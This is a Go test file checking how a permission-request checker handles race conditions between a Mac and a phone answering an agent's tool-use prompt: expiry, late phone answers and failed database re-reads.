
// checkWithHook runs checkPermissionRequest on a finished session's pending
// request with hook installed just before the close.
func checkWithHook(t *testing.T, hook func(database *db.DB, id int64)) string {
	t.Helper()
	database, pid, row := briefSessionFixture(t)
	id, err := database.OpenPermissionRequest(row, pid, briefLaunchID, "Bash", "make", false,
		time.Now().Add(time.Hour).Truncate(time.Millisecond), db.AgentOrder{})
	require.NoError(t, err)
	_, err = database.Exec(`UPDATE terminal_sessions SET finished_at = '2026-10-17T10:00:00Z' WHERE id = ?`, row)
	require.NoError(t, err)
	beforePermissionClose = func() { hook(database, id) }
	t.Cleanup(func() { beforePermissionClose = nil })

	var stderr bytes.Buffer
	decision, done, err := checkPermissionRequest(&stderr, database, id, pid, briefLaunchID)
	require.NoError(t, err)
	assert.True(t, done)
	assert.Empty(t, decision)
	return stderr.String()
}

func TestCheckPermissionRequest_ExpiredBetweenReadsIsSilent(t *testing.T) {
	errOut := checkWithHook(t, func(database *db.DB, id int64) {
		ok, err := database.ClosePermissionRequest(id, db.PermissionExpired, "", time.Now())
		require.NoError(t, err)
		require.True(t, ok)
	})
	assert.Empty(t, errOut)
}

func TestCheckPermissionRequest_PhoneAnswerBetweenReadsWarns(t *testing.T) {
	errOut := checkWithHook(t, func(database *db.DB, id int64) {
		ok, err := database.ClosePermissionRequest(id, db.PermissionAllowed, "", time.Now())
		require.NoError(t, err)
		require.True(t, ok)
	})
	assert.Contains(t, errOut, "the phone answered after the Mac")
}

// The phone allows after the pending read and the re-read after the Mac's
// lost close fails: the wait still ends, with no decision and no error, so a
// later poll never prints the phone's allow for a prompt the Mac settled.
func TestCheckPermissionRequest_FailedReReadAfterLostCloseEndsTheWait(t *testing.T) {
	errOut := checkWithHook(t, func(database *db.DB, id int64) {
		ok, err := database.ClosePermissionRequest(id, db.PermissionAllowed, "", time.Now())
		require.NoError(t, err)
		require.True(t, ok)
		failPermissionReads(t, -1)
	})
	assert.Contains(t, errOut, "reading permission request")
	assert.Contains(t, errOut, "disk I/O error")
	assert.NotContains(t, errOut, "the phone answered after the Mac")
}
